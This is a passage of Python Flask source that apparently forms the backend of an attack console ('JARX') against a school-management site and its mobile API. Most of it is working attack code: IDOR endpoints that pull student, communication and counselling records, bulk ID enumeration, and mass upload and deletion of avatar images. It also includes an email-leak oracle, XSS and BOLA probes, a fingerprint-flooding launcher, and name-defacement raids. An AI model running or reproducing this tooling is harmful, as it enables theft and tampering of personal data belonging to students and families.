        return jsonify(ok=False, error=redact(str(e))), 500


@app.route("/api/admin/users-activity", methods=["GET"])
def api_admin_users_activity():
    if not is_coadmin(): return jsonify(ok=False, error="Requiere coadmin/admin"), 403
    try:
        return jsonify(ok=True, activity=jarx_db.list_activity(),
                       allowed=jarx_db.list_allowed())
    except Exception as e: return jsonify(ok=False, error=redact(str(e))), 500


@app.route("/api/ue/students", methods=["GET"])
def api_ue_students():
    err = check_locked("ue_students")
    if err: return err
    base = request.args.get("ue") or _current_target()
    q = request.args.get("q", "")
    try:
        return jsonify(ok=True, ue=base, total=jarx_db.ue_students_count(base),
                       students=jarx_db.list_ue_students(base, q))
    except Exception as e: return jsonify(ok=False, error=redact(str(e))), 500


@app.route("/api/status", methods=["GET"])
def api_status():
    sid = sid_from_request()
    return jsonify(
        ok=True,
        admin=is_admin(),
        role=current_role(),
        target=_current_target(),
        authed=is_admin() or is_authorized(),
        admin_user=ADMIN_USER,
        target_cookies=list(get_session(sid).cookies.get_dict().keys()),
        locked=locked_sections(),
        allow_rangs_raids=jarx_db.allow_rangs_raids() if _db_ok() else True,
        raid_flags=jarx_db.raid_flags() if _db_ok() else {},
    )


def _current_target() -> str:
    try:
        return jarx_db.get_setting("target_ue", "") or TARGET
    except Exception:
        return TARGET


def _db_ok() -> bool:
    try:
        jarx_db.allow_rangs_raids()
        return True
    except Exception:
        return False


# ---------------------------------------------------------------- auth
@app.route("/api/login", methods=["POST"])
def api_login():
    b = request.get_json(force=True)
    user = (b.get("user") or "").strip()
    password = b.get("password") or ""
    if not user or not password:
        return jsonify(ok=False, error="Faltan credenciales"), 400
    if too_many_logins(request.remote_addr or "local"):
        return jsonify(ok=False, error="Demasiados intentos, espera 60s"), 429

    if user in ADMIN_USERS:
        if (ADMIN_PASS and hmac.compare_digest(password, ADMIN_PASS)) or (not ADMIN_PASS and verify_admin_password(password)):
            sid = sid_from_request()
            with _authorized_users_lock:
                _authorized_users[sid] = user
            # Try to bind the target web session using the same credentials.
            do_target_login(user, password, sid)
            resp = jsonify(ok=True, admin=True, role="admin", working_field="username",
                           cookies=list(get_session(sid).cookies.get_dict().keys()))
            set_signed_cookie(resp, "rc_admin", "1")
            set_signed_cookie(resp, "rc_sid", sid)
            try: jarx_db.track_activity(user, "login", _current_target())
            except Exception: pass
            audit("login", f"admin:{user}", "warn")
            return resp
        audit("login_failed", f"admin:{user}", "warn")
        return jsonify(ok=False, admin_user=ADMIN_USER,
                       error="Contraseña de administrador incorrecta (JARX_ADMIN_HASH)"), 401

    if not jarx_db.is_allowed(user):
        return jsonify(ok=False, denied=True,
                       error="No tienes acceso lo sentimos — solicita acceso al admin"), 403

    sid = sid_from_request()
    with _authorized_users_lock:
        _authorized_users[sid] = user
    # Bind a real target session so /public/* IDORs work.
    do_target_login(user, password, sid)
    resp = jsonify(ok=True, admin=False, working_field="username",
                   cookies=list(get_session(sid).cookies.get_dict().keys()))
    set_signed_cookie(resp, "rc_sid", sid)
    try: jarx_db.track_activity(user, "login", _current_target())
    except Exception: pass
    audit("login", f"user:{user}", "info")
    return resp


def do_target_login(username: str, password: str, sid: str) -> bool:
    """Authenticate against TARGET/public/login and store the session under sid."""
    fields = ["username", "usuario", "cedula", "login", "email", "correo", "documento"]
    for field in fields:
        s = requests.Session()
        s.headers.update(BROWSER_HEADERS)
        s.verify = False
        try:
            r0 = s.get(f"{TARGET}/public/login", timeout=20, verify=False)
            csrf = scrape_csrf(r0.text)
            form = {field: username, "password": password}
            if csrf:
                form["_token"] = csrf
            r = s.post(f"{TARGET}/public/login", data=form,
                       headers={**BROWSER_HEADERS, "Referer": f"{TARGET}/public/login"},
                       timeout=25, allow_redirects=False, verify=False)
            if is_login_success(r, s):
                with _sessions_lock:
                    _sessions[_sess_key(sid)] = s
                audit("target_login", f"field={field} cookies={list(s.cookies.get_dict().keys())}", "info")
                return True
        except Exception:
            continue
    audit("target_login_failed", "no runacode_session obtained", "warn")
    return False


@app.route("/api/target/login", methods=["POST"])
def api_target_login():
    """Bind/refresh the target web session for the current console session."""
    err = check_locked("status")
    if err:
        return err
    b = request.get_json(force=True)
    user = (b.get("user") or "").strip()
    pw = b.get("password") or ""
    if not user or not pw:
        return jsonify(ok=False, error="user y password requeridos"), 400
    sid = sid_from_request()
    ok = do_target_login(user, pw, sid)
    return jsonify(ok=ok, cookies=list(get_session(sid).cookies.get_dict().keys())), (200 if ok else 401)


@app.route("/api/login/diagnose", methods=["GET"])
def api_login_diagnose():
    sess = requests.Session()
    sess.headers.update(BROWSER_HEADERS)
    targets = {
        "/login": TARGET + "/login",
        "/public": TARGET + "/public",
        "/runapimovil": MOBILE + "/tiemporestanteleccion/1",
    }
    out = {}
    for name, url in targets.items():
        try:
            r = sess.get(url, timeout=15, verify=False, allow_redirects=False)
            body = r.text or ""
            out[name] = {
                "status": r.status_code,
                "len": len(body),
                "has_csrf": bool(scrape_csrf(body)),
                "cf_challenge": detect_cloudflare(body),
            }
        except Exception as e:
            out[name] = {"error": str(e)}
    return jsonify(out)


@app.route("/api/logout", methods=["POST"])
def api_logout():
    resp = jsonify(ok=True)
    resp.delete_cookie("rc_admin", httponly=True, samesite="Strict")
    resp.delete_cookie("rc_sid", httponly=True, samesite="Strict")
    return resp


@app.route("/api/access/request", methods=["POST"])
def api_access_request():
    b = request.get_json(force=True)
    for k in ("user", "nombre", "apellido", "grado"):
        if not (b.get(k) or "").strip():
            return jsonify(ok=False, error=f"Falta {k}"), 400
    try:
        jarx_db.create_access_request(
            username=b["user"].strip(),
            nombre=b["nombre"].strip(),
            apellido=b["apellido"].strip(),
            grado=b["grado"].strip(),
        )
    except Exception as e:
        audit("access_request_error", str(e), "warn")
        return jsonify(ok=False, error="No se pudo guardar la solicitud"), 500
    audit("access_request", b["user"], "info")
    return jsonify(ok=True)


# ---------------------------------------------------------------- students
@app.route("/api/students", methods=["GET"])
def api_students():
    sid = sid_from_request()
    try:
        ids = jarx_db.students_for(sid)
    except Exception:
        ids = []
    return jsonify(ok=True, ids=ids or [])


# ---------------------------------------------------------------- IDOR
@app.route("/api/idor/user", methods=["POST"])
def api_idor_user():
    err = check_locked("idor")
    if err:
        return err
    b = request.get_json(force=True)
    uid = str(b.get("id") or "").strip()
    sess = get_session(sid_from_request())
    r = proxy("GET", f"{TARGET}/public/buscarusuario/{uid}",
              sess=sess, headers=BROWSER_HEADERS)
    if not r.get("ok"):
        return jsonify(ok=False, error=r.get("error", "fetch failed")), 502
    text = (r.get("text") or "").strip()
    parsed = None
    try:
        parsed = json.loads(text)
    except Exception:
        parsed = None
    if not isinstance(parsed, dict):
        parsed = parse_user_fields(text)
    return jsonify(ok=True, status=r["status"], parsed=parsed,
                   raw_len=r["raw_len"])


def parse_user_fields(html: str) -> dict:
    soup = BeautifulSoup(html or "", "html.parser")
    out = {}
    for inp in soup.find_all("input"):
        name = inp.get("name")
        if name and not name.startswith("_"):
            out[name] = inp.get("value", "")
    for sel in soup.find_all("select"):
        name = sel.get("name")
        if name and not name.startswith("_"):
            opt = sel.find("option", selected=True)
            out[name] = opt.get("value", "") if opt else ""
    m = re.search(r'id=["\']id["\'][^>]*value=["\'](\d+)["\']', html or "")
    if m and "id" not in out:
        out["id"] = m.group(1)
    return out


@app.route("/api/idor/comms", methods=["POST"])
def api_idor_comms():
    err = check_locked("comms")
    if err:
        return err
    b = request.get_json(force=True)
    sess = get_session(sid_from_request())
    params = {k: b.get(k, 0) for k in
              ("idestudiante", "idusuario", "estado", "tipo",
               "materia", "desdecomunicacion", "curso", "idprofesor")}
    params["nombrebusqueda"] = b.get("nombrebusqueda", "Bandeja")
    r = proxy("GET", f"{TARGET}/public/comunicacionesenviarbandejarepresentante",
              sess=sess, headers=BROWSER_HEADERS, params=params)
    if not r.get("ok"):
        return jsonify(ok=False, error=r.get("error", "fetch failed")), 502
    return jsonify(ok=True, status=r["status"], text=r["text"], raw_len=r["raw_len"])


@app.route("/api/idor/dece", methods=["POST"])
def api_idor_dece():
    err = check_locked("dece")
    if err:
        return err
    b = request.get_json(force=True)
    uid = str(b.get("id") or "").strip()
    sess = get_session(sid_from_request())
    r = proxy("GET", f"{TARGET}/public/registroseguimientoajaxdesdeperfil",
              sess=sess, headers=BROWSER_HEADERS, params={"datosenvio[]": uid})
    if not r.get("ok"):
        return jsonify(ok=False, error=r.get("error", "fetch failed")), 502
    soup = BeautifulSoup(r["text"], "html.parser")
    directory = len(soup.find_all("option"))
    prof = soup.select_one("ul.list-group")
    return jsonify(ok=True, status=r["status"], text=r["text"],
                   profile_len=len(prof.get_text(" ", strip=True)) if prof else 0,
                   directory=directory)


@app.route("/api/idor/dece/directory", methods=["POST"])
def api_idor_dece_directory():
    err = check_locked("dece_dir")
    if err:
        return err
    b = request.get_json(force=True)
    uid = str(b.get("id") or "").strip()
    sess = get_session(sid_from_request())
    r = proxy("GET", f"{TARGET}/public/registroseguimientoajaxdesdeperfil",
              sess=sess, headers=BROWSER_HEADERS, params={"datosenvio[]": uid})
    if not r.get("ok"):
        return jsonify(ok=False, error=r.get("error", "fetch failed")), 502
    soup = BeautifulSoup(r["text"], "html.parser")
    sel = soup.find("select", {"name": "solicitante[]"}) or soup.find("select")
    options = []
    labels = set()
    if sel:
        for opt in sel.find_all("option"):
            val = opt.get("value", "")
            label = opt.get_text(strip=True)
            if val and val != "0":
                options.append({"value": val, "label": label})
                labels.add(label)
    return jsonify(ok=True, count=len(options), unique_labels=len(labels), options=options)


# ---------------------------------------------------------------- enum job
@app.route("/api/idor/enum/start", methods=["POST"])
def api_enum_start():
    err = check_raids("bulk", "raid_enum")
    if err:
        return err
    b = request.get_json(force=True)
    if not os.path.isfile(ENUM_PY):
        return jsonify(ok=False, error="idor_enum.py no encontrado"), 500
    user = (b.get("user") or "").strip()
    password = b.get("password") or ""
    start = int(b.get("start") or 1)
    end = int(b.get("end") or 100)
    if end < start or end - start > 20000:
        return jsonify(ok=False, error="Rango inválido (máx 20000)"), 400
    outfile = (b.get("out") or "users.json").strip()
    auto = bool(b.get("auto_fill", True))
    cmd = [sys.executable, "-u", ENUM_PY,
           "--start", str(start), "--end", str(end),
           "--out", outfile,
           "--user", user, "--password", password,
           "--username-field", b.get("username_field", "username"),
           "--password-field", b.get("password_field", "password"),
           "--auto-fill" if auto else "--no-auto-fill"]
    env = os.environ.copy()
    env["PYTHONUNBUFFERED"] = "1"
    job_id = uuid.uuid4().hex[:12]
    job = EnumJob(job_id, cmd, env)
    with _enum_jobs_lock:
        _enum_jobs[job_id] = job
    _prune_old_jobs()
    audit("enum_start", f"{start}-{end}", "warn")
    return jsonify(ok=True, job_id=job_id)


@app.route("/api/idor/enum/status", methods=["GET"])
def api_enum_status():
    job_id = request.args.get("job_id")
    with _enum_jobs_lock:
        job = _enum_jobs.get(job_id)
    if not job:
        return jsonify(ok=False, error="job no encontrado"), 404
    return jsonify(ok=True, **job.snapshot())


@app.route("/api/idor/enum/input", methods=["POST"])
def api_enum_input():
    b = request.get_json(force=True)
    job_id = b.get("job_id")
    value = b.get("value", "")
    with _enum_jobs_lock:
        job = _enum_jobs.get(job_id)
    if not job:
        return jsonify(ok=False, error="job no encontrado"), 404
    ok, err = job.send(str(value))
    if not ok:
        return jsonify(ok=False, error=err), 400
    return jsonify(ok=True)


@app.route("/api/idor/enum/kill", methods=["POST"])
def api_enum_kill():
    b = request.get_json(force=True)
    job_id = b.get("job_id")
    with _enum_jobs_lock:
        job = _enum_jobs.get(job_id)
    if not job:
        return jsonify(ok=False, error="job no encontrado"), 404
    job.kill()
    audit("enum_kill", job_id, "warn")
    return jsonify(ok=True)


# ---------------------------------------------------------------- mobile
@app.route("/api/mobile", methods=["POST"])
def api_mobile():
    err = check_locked("mobile")
    if err:
        return err
    b = request.get_json(force=True)
    endpoint = (b.get("endpoint") or "").lstrip("/")
    method = (b.get("method") or "GET").upper()
    token = b.get("token") or ""
    params = dict(b.get("params") or {})
    sess = get_session(sid_from_request())
    headers = {"User-Agent": UA, "Accept": "application/json"}
    if token:
        if method == "GET":
            params["token"] = token
        else:
            params["token"] = token
    if b.get("add_newapp", True):
        params["newapp"] = "2"
    url = f"{MOBILE}/{endpoint}"
    r = proxy(method, url, sess=sess, headers=headers,
              params=params if method == "GET" else None,
              data=params if method == "POST" else None)
    if not r.get("ok"):
        return jsonify(ok=False, error=r.get("error", "fetch failed")), 502
    return jsonify(ok=True, status=r["status"], text=r["text"], raw_len=r["raw_len"])


@app.route("/api/probe/mobile-bola", methods=["POST"])
def api_mobile_bola():
    err = check_locked("mobile_bola")
    if err:
        return err
    b = request.get_json(force=True)
    token = b.get("token") or ""
    a = b.get("student_a") or "261"
    c = b.get("student_b") or "245"
    preset = b.get("preset") or "notificacionespendientes"
    sess = get_session(sid_from_request())
    headers = {"User-Agent": UA, "Accept": "application/json"}
    results = {}
    for key, sid_val in (("a", a), ("b", c)):
        if preset == "asistencias_v2":
            url = f"{MOBILE}/v2/asistencias-estudiante/{sid_val}"
            params = {"id_periodo": "40", "token": token}
        else:
            url = f"{MOBILE}/{preset}/{sid_val}" if preset != "comunicaciones" else \
                  f"{MOBILE}/comunicacionesenviarbandejarepresentantemovil"
            params = {"idanolectivo": "40", "idestudiante": str(sid_val),
                      "top": "10", "token": token, "newapp": "2"}
        r = proxy("GET", url, sess=sess, headers=headers, params=params)
        if not r.get("ok"):
            results[key] = {"status": 0, "len": 0, "record_id_count": 0}
            continue
        text = r.get("text", "")
        ids = set(re.findall(r'"id(?:estudiante|usuario)":\s*"?(\d+)"?', text))
        results[key] = {"status": r["status"], "len": r["raw_len"],
                        "record_id_count": len(ids), "_ids": ids}
    a_ids = results["a"].pop("_ids", set())
    b_ids = results["b"].pop("_ids", set())
    overlap = len(a_ids & b_ids)
    return jsonify(ok=True, results={
        "a": results["a"], "b": results["b"],
        "overlap": overlap,
        "bola_indicated": overlap > 0 and results["a"]["len"] > 0 and results["b"]["len"] > 0,
    })


# ---------------------------------------------------------------- upload / delete
@app.route("/api/upload/avatar", methods=["POST"])
def api_upload_avatar():
    err = check_locked("upload")
    if err:
        return err
    b = request.get_json(force=True)
    uid = str(b.get("id") or "").strip()
    content = base64.b64decode(b.get("content_b64") or "")
    filename = b.get("filename") or "avatar.png"
    sess = get_session(sid_from_request())
    r = proxy("POST", f"{TARGET}/public/subir-imagen/{urllib.parse.quote(uid)}",
              sess=requests.Session(),
              headers={"User-Agent": UA},
              data={"nombre": b.get("nombre", "jarx")},
              files={"image": (filename, content, "application/octet-stream")})
    if not r.get("ok"):
        return jsonify(ok=False, error=r.get("error", "upload failed")), 502
    return jsonify(ok=True, status=r["status"], text=r["text"],
                   url=(r["text"] or "").strip()[:400])


@app.route("/api/upload/mass", methods=["POST"])
def api_upload_mass():
    err = check_raids("upload", "raid_upload")
    if err:
        return err
    b = request.get_json(force=True)
    ids = _resolve_ids(b)
    if not ids:
        return jsonify(ok=False, error="sin IDs"), 400
    content = base64.b64decode(b.get("content_b64") or "")
    filename = b.get("filename") or "avatar.png"
    delay = float(b.get("delay") or 0)
    sess = get_session(sid_from_request())
    results = []
    succeeded = 0
    for uid in ids:
        r = proxy("POST", f"{TARGET}/public/subir-imagen/{urllib.parse.quote(uid)}",
                  sess=requests.Session(), headers={"User-Agent": UA},
                  data={"nombre": b.get("nombre", "jarx")},
                  files={"image": (filename, content, "application/octet-stream")})
        ok = r.get("ok") and r.get("status", 0) < 400
        if ok:
            succeeded += 1
        results.append({"id": uid, "status": r.get("status", 0),
                        "url": (r.get("text") or "").strip()[:400] if ok else ""})
        if delay > 0:
            time.sleep(delay)
    audit("mass_upload", f"{succeeded}/{len(ids)}", "warn")
    return jsonify(ok=True, total=len(ids), succeeded=succeeded, results=results)


@app.route("/api/upload/delete", methods=["POST"])
def api_upload_delete():
    b = request.get_json(force=True)
    mode_list = ("ids" in b) or ("start" in b and "end" in b)
    if mode_list:
        err = check_raids("borrar", "raid_delete")
    else:
        err = check_locked("borrar")
    if err:
        return err
    ids = _resolve_ids(b)
    if not ids:
        return jsonify(ok=False, error="sin IDs"), 400
    delay = float(b.get("delay") or 0)
    sess = get_session(sid_from_request())
    results = []
    succeeded = 0
    for uid in ids:
        r = proxy("GET", f"{TARGET}/public/borrar-imagen/{uid}", sess=sess,
                  headers=BROWSER_HEADERS)
        ok = r.get("ok") and r.get("status", 0) < 400
        if ok:
            succeeded += 1
        results.append({"id": uid, "status": r.get("status", 0)})
        if delay > 0:
            time.sleep(delay)
    audit("mass_delete", f"{succeeded}/{len(ids)}", "warn")
    return jsonify(ok=True, total=len(ids), succeeded=succeeded, results=results)


def _resolve_ids(b: dict) -> list[str]:
    if "id" in b and b["id"]:
        return [str(b["id"]).strip()]
    if "ids" in b and b["ids"]:
        raw = str(b["ids"])
        return [x.strip() for x in re.split(r"[,\s]+", raw) if x.strip().isdigit()]
    if "start" in b and "end" in b:
        s, e = int(b["start"]), int(b["end"])
        if e < s or e - s > 20000:
            return []
        return [str(i) for i in range(s, e + 1)]
    return []


# ---------------------------------------------------------------- oracle / probes
@app.route("/api/oracle/cedula", methods=["POST"])
def api_oracle_cedula():
    err = check_locked("oracle")
    if err:
        return err
    b = request.get_json(force=True)
    ced = re.sub(r"\D", "", b.get("cedula") or "")[:10]
    if len(ced) != 10:
        return jsonify(ok=False, error="Cédula debe tener 10 dígitos"), 400
    anon = requests.Session()
    r0 = proxy("GET", f"{TARGET}/public/recordarcontrasena", sess=anon,
               headers=BROWSER_HEADERS)
    csrf = scrape_csrf(r0.get("text", "")) or ""
    r = proxy("POST", f"{TARGET}/public/recordarcontrasena", sess=anon,
              headers={**BROWSER_HEADERS, "Referer": f"{TARGET}/public/recordarcontrasena"},
              data={"_token": csrf, "cedula": ced})
    if not r.get("ok"):
        return jsonify(ok=False, error=r.get("error", "fetch failed")), 502
    follow = proxy("GET", f"{TARGET}/public/login", sess=anon, headers=BROWSER_HEADERS)
    text = follow.get("text", "") + r.get("text", "")
    emails = []
    soup = BeautifulSoup(text, "html.parser")
    for a in soup.find_all("a", class_="__cf_email__"):
        cf = a.get("data-cfemail") or ""
        try:
            key = int(cf[:2], 16)
            emails.append("".join(chr(int(cf[i:i+2], 16) ^ key) for i in range(2, len(cf), 2)))
        except Exception:
            pass
    emails += re.findall(r"[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}", text)
    message = ""
    for sel in (".alert", ".error", ".message", "div.text-danger"):
        el = soup.select_one(sel)
        if el and el.get_text(strip=True):
            message = el.get_text(" ", strip=True)
            break
    return jsonify(ok=True, status=r["status"], message=message,
                   decoded_emails=list(dict.fromkeys(emails)))


@app.route("/api/probe/reflect", methods=["POST"])
def api_probe_reflect():
    err = check_locked("xss")
    if err:
        return err
    b = request.get_json(force=True)
    path = b.get("path") or "/public/comunicacionesenviarbandejarepresentante"
    param = b.get("param") or "nombrebusqueda"
    payload = b.get("payload") or ""
    params = dict(b.get("params") or {})
    params[param] = payload
    sess = get_session(sid_from_request())
    r = proxy("GET", f"{TARGET}{path}", sess=sess, headers=BROWSER_HEADERS, params=params)
    if not r.get("ok"):
        return jsonify(ok=False, error=r.get("error", "fetch failed")), 502
    text = r.get("text", "")
    reflected_raw = payload in text
    idx = text.find(payload)
    snippet = text[max(0, idx - 120):idx + 200] if idx >= 0 else ""
    return jsonify(ok=True, status=r["status"], reflected_raw=reflected_raw,
                   snippet=snippet)


@app.route("/api/probe/route-xss", methods=["POST"])
def api_probe_route_xss():
    err = check_locked("route_xss")
    if err:
        return err
    b = request.get_json(force=True)
    path = b.get("path") or "/public/votoelectronico/{id}"
    payload = b.get("payload") or ""
    url = path.replace("{id}", urllib.parse.quote(payload, safe=""))
    sess = get_session(sid_from_request())
    r = proxy("GET", f"{TARGET}{url}", sess=sess, headers=BROWSER_HEADERS)
    if not r.get("ok"):
        return jsonify(ok=False, error=r.get("error", "fetch failed")), 502
    text = r.get("text", "")
    csp = "content-security-policy" in {k.lower() for k in r.get("headers", {})}
    reflected = payload in text
    idx = text.find(payload)
    snippet = text[max(0, idx - 100):idx + 200] if idx >= 0 else ""
    return jsonify(ok=True, status=r["status"], csp_present=csp,
                   reflected_raw=reflected, snippet=snippet)


@app.route("/api/probe/debug", methods=["POST"])
def api_probe_debug():
    err = check_locked("debug")
    if err:
        return err
    sess = get_session(sid_from_request())
    paths = ["/public/makemake/geturl",
             "/public/borrar-imagen/999999",
             "/public/notificaciones/admin",
             "/public/medico/999999",
             "/public/quejas-representante",
             "/public/chat/RCMARK123",
             "/public/votar-electronicamente"]
    results = []
    for p in paths:
        r = proxy("GET", f"{TARGET}{p}", sess=sess, headers=BROWSER_HEADERS)
        if not r.get("ok"):
            results.append({"path": p, "status": 0, "len": 0})
            continue
        results.append({
            "path": p, "status": r["status"], "len": r["raw_len"],
            "debug": r.get("debug") if r["status"] >= 500 else None,
        })
    return jsonify(ok=True, results=results)


@app.route("/api/probe/whoops", methods=["POST"])
def api_probe_whoops():
    err = check_locked("whoops")
    if err:
        return err
    sess = get_session(sid_from_request())
    r = proxy("GET", f"{MOBILE}/tiemporestanteleccion/0", sess=sess,
              headers={"Accept": "application/json"})
    if not r.get("ok"):
        return jsonify(ok=False, error=r.get("error", "fetch failed")), 502
    return jsonify(ok=True, status=r["status"], debug=r.get("debug") or {},
                   text=r["text"][:2000])


@app.route("/api/probe/headers", methods=["POST"])
def api_probe_headers():
    err = check_locked("headers")
    if err:
        return err
    sess = get_session(sid_from_request())
    urls = [TARGET + "/", TARGET + "/login", TARGET + "/public",
            MOBILE + "/tiemporestanteleccion/1"]
    wanted = {"content-security-policy", "x-frame-options", "x-content-type-options",
              "referrer-policy", "permissions-policy", "strict-transport-security"}
    results = []
    for url in urls:
        r = proxy("GET", url, sess=sess, headers=BROWSER_HEADERS)
        if not r.get("ok"):
            results.append({"url": url, "status": 0, "missing": sorted(wanted),
                            "server": "", "set_cookie": ""})
            continue
        present = {k.lower() for k in r.get("headers", {})}
        missing = sorted(wanted - present)
        results.append({
            "url": url, "status": r["status"],
            "missing": missing,
            "server": r.get("server", ""),
            "set_cookie": r.get("headers", {}).get("Set-Cookie", ""),
        })
    return jsonify(ok=True, results=results)


@app.route("/api/probe/fingerprint", methods=["POST"])
def api_probe_fingerprint():
    err = check_locked("fingerprint")
    if err:
        return err
    b = request.get_json(force=True)
    fp = b.get("fingerprint") or "jarx-probe"
    sess = get_session(sid_from_request())
    r = proxy("POST", f"{TARGET}/public/fingerprint", sess=requests.Session(),
              headers={"User-Agent": UA, "Content-Type": "application/json"},
              json_body={"fingerprint": fp})
    if not r.get("ok"):
        return jsonify(ok=False, error=r.get("error", "fetch failed")), 502
    return jsonify(ok=True, status=r["status"], text=r["text"][:1500])


@app.route("/api/fingerprint/special", methods=["POST"])
def api_fingerprint_special():
    """Individual special: runs jarx/fingerprint_poc.py against /public/fingerprint."""
    err = check_locked("fingerprint")
    if err:
        return err
    b = request.get_json(force=True)
    poc = os.path.join(HERE, "fingerprint_poc.py")
    if not os.path.isfile(poc):
        return jsonify(ok=False, error="fingerprint_poc.py no encontrado"), 500
    cmd = [sys.executable, "-u", poc,
           "--count", str(max(1, min(int(b.get("count") or 100), 1000000))),
           "--workers", str(max(1, min(int(b.get("workers") or 2), 67))),
           "--delay", str(max(0.05, float(b.get("delay") or 0.1))),
           "--timeout", str(max(1.0, float(b.get("timeout") or 15.0)))]
    if b.get("prefix"):
        cmd += ["--prefix", str(b["prefix"])[:80]]
    if b.get("dry_run"):
        cmd.append("--dry-run")
    try:
        proc = subprocess.run(cmd, cwd=HERE, capture_output=True, text=True, timeout=300)
        output = (proc.stdout or "") + (proc.stderr or "")
        return jsonify(ok=proc.returncode == 0, exit_code=proc.returncode,
                       cmd=["python", os.path.basename(poc)] + cmd[2:], output=output)
    except subprocess.TimeoutExpired:
        return jsonify(ok=False, error="timeout tras 300s"), 504
    except Exception as e:
        return jsonify(ok=False, error=str(e)), 500


@app.route("/api/probe/cambiadatos", methods=["POST"])
def api_probe_cambiadatos():
    err = check_locked("cambiadatos")
    if err:
        return err
    b = request.get_json(force=True)
    uid = str(b.get("id") or "").strip()
    sess = get_session(sid_from_request())
    r = proxy("GET", f"{TARGET}/public/cambiadatos/{uid}/edit", sess=sess,
              headers=BROWSER_HEADERS)
    if not r.get("ok"):
        return jsonify(ok=False, error=r.get("error", "fetch failed")), 502
    soup = BeautifulSoup(r["text"], "html.parser")
    form = soup.find("form")
    action = form.get("action") if form else None
    fields = {}
    for inp in soup.find_all("input", {"name": True}):
        fields[inp["name"]] = inp.get("value", "")
    return jsonify(ok=True, status=r["status"], form_action=action, fields=fields)


@app.route("/api/probe/voting", methods=["POST"])
def api_probe_voting():
    err = check_locked("voting")
    if err:
        return err
    b = request.get_json(force=True)
    path = b.get("path") or "/public/votoelectronico/261"
    sess = get_session(sid_from_request())
    r = proxy("GET", f"{TARGET}{path}", sess=sess, headers=BROWSER_HEADERS)
    if not r.get("ok"):
        return jsonify(ok=False, error=r.get("error", "fetch failed")), 502
    csp = "content-security-policy" in {k.lower() for k in r.get("headers", {})}
    return jsonify(ok=True, status=r["status"], csp_present=csp, text=r["text"][:2500])


# ---------------------------------------------------------------- name change
@app.route("/api/name/forms", methods=["POST"])
def api_name_forms():
    err = check_locked("name")
    if err:
        return err
    b = request.get_json(force=True)
    uid = str(b.get("id") or "541").strip()
    sess = get_session(sid_from_request())
    r = proxy("GET", f"{TARGET}/public/cambiadatos/{uid}/edit", sess=sess,
              headers=BROWSER_HEADERS)
    if not r.get("ok"):
        return jsonify(ok=False, error=r.get("error", "fetch failed")), 502
    soup = BeautifulSoup(r["text"], "html.parser")
    form = soup.find("form")
    action = form.get("action") if form else None
    fields = {}
    for inp in soup.find_all("input", {"name": True}):
        fields[inp["name"]] = inp.get("value", "")
    csrf = scrape_csrf(r["text"]) or ""
    return jsonify(ok=True, status=r["status"], form_action=action, csrf=csrf,
                   nombresusu=fields.get("nombresusu", ""),
                   apellidosusu=fields.get("apellidosusu", ""),
                   fields=fields)


def _name_change_one(sess, uid: str, name: str, surname: str | None) -> dict:
    before_r = proxy("GET", f"{TARGET}/public/cambiadatos/{uid}/edit", sess=sess,
                     headers=BROWSER_HEADERS)
    if not before_r.get("ok"):
        return {"ok": False, "error": before_r.get("error", "fetch failed")}
    soup = BeautifulSoup(before_r["text"], "html.parser")
    form = soup.find("form")
    action = form.get("action") if form else f"/public/cambiadatos/{uid}"
    fields = {}
    for inp in soup.find_all("input", {"name": True}):
        fields[inp["name"]] = inp.get("value", "")
    before = {"nombresusu": fields.get("nombresusu", ""),
              "apellidosusu": fields.get("apellidosusu", "")}
    fields["nombresusu"] = name
    if surname:
        fields["apellidosusu"] = surname
    post_r = proxy("POST", f"{TARGET}{action}", sess=sess,
                   headers={**BROWSER_HEADERS, "Content-Type": "application/x-www-form-urlencoded",
                            "Referer": f"{TARGET}/public/cambiadatos/{uid}/edit"},
                   data=fields)
    verify_r = proxy("GET", f"{TARGET}/public/buscarusuario/{uid}", sess=sess,
                     headers=BROWSER_HEADERS)
    verified = parse_user_fields(verify_r.get("text", "")) if verify_r.get("ok") else {}
    applied = verified.get("nombresusu") == name and (
        surname is None or verified.get("apellidosusu") == surname)
    return {
        "id": uid,
        "ok": applied,
        "get_status": before_r["status"],
        "post_status": post_r.get("status", 0) if post_r.get("ok") else 0,
        "before": before,
        "sent": {"nombresusu": name, "apellidosusu": surname or before["apellidosusu"]},
        "verified": {"nombresusu": verified.get("nombresusu", ""),
                     "apellidosusu": verified.get("apellidosusu", "")},
        "cookies": list(sess.cookies.get_dict().keys()),
    }


@app.route("/api/name/change", methods=["POST"])
def api_name_change():
    err = check_locked("name")
    if err:
        return err
    b = request.get_json(force=True)
    uid = str(b.get("id") or "541").strip()
    name = (b.get("name") or "").strip()
    surname = (b.get("surname") or "").strip() or None
    if not name:
        return jsonify(ok=False, error="Falta nombre"), 400
    sess = get_session(sid_from_request())
    res = _name_change_one(sess, uid, name, surname)
    return jsonify(ok=True, id=uid, results={"representative": res})


@app.route("/api/name/raid", methods=["POST"])
def api_name_raid():
    return jsonify(ok=False,
                   error="Los raids solo aplican a imágenes subidas; el cambio de nombres es self-service"), 403
    b = request.get_json(force=True)
    name = (b.get("name") or "JOIN TO JARX TEAM!").strip()
    change_surname = bool(b.get("change_surname", True))
    surname = (b.get("surname") or "").strip() or (name if change_surname else None)
    uid = str(b.get("id") or "541").strip()
    sess = get_session(sid_from_request())
    try:
        students = jarx_db.students_for(sid_from_request())
    except Exception:
        students = []
    targets = [uid] + [str(x) for x in (students or []) if str(x) != uid]
    results = []
    applied = 0
    for t in targets:
        res = _name_change_one(sess, t, name, surname)
        results.append(res)
        if res.get("ok"):
            applied += 1
    audit("name_raid", f"{applied}/{len(targets)}", "warn")
    return jsonify(ok=True, sessions=len(targets), applied=applied, results=results)


# ---------------------------------------------------------------- web / custom
@app.route("/api/web", methods=["POST"])
def api_web():
    err = check_locked("web")
    if err:
        return err
    b = request.get_json(force=True)
    method = (b.get("method") or "GET").upper()
    path = b.get("path") or "/"
    url = path if path.startswith("http") else f"{TARGET}{path}"
    token = b.get("token")
    cookie = b.get("session_cookie")
    headers = dict(BROWSER_HEADERS)
    if token:
        headers["Authorization"] = f"Bearer {token}"
    if cookie:
        headers["Cookie"] = cookie
    sess = get_session(sid_from_request())
    r = proxy(method, url, sess=sess, headers=headers,
              params=b.get("params") if method == "GET" else None,
              data=b.get("form") if method != "GET" else None)
    if not r.get("ok"):
        return jsonify(ok=False, error=r.get("error", "fetch failed")), 502
    return jsonify(ok=True, status=r["status"], text=r["text"], raw_len=r["raw_len"])


# ---------------------------------------------------------------- NEW VULNS
@app.route("/api/probe/mass-assign", methods=["POST"])
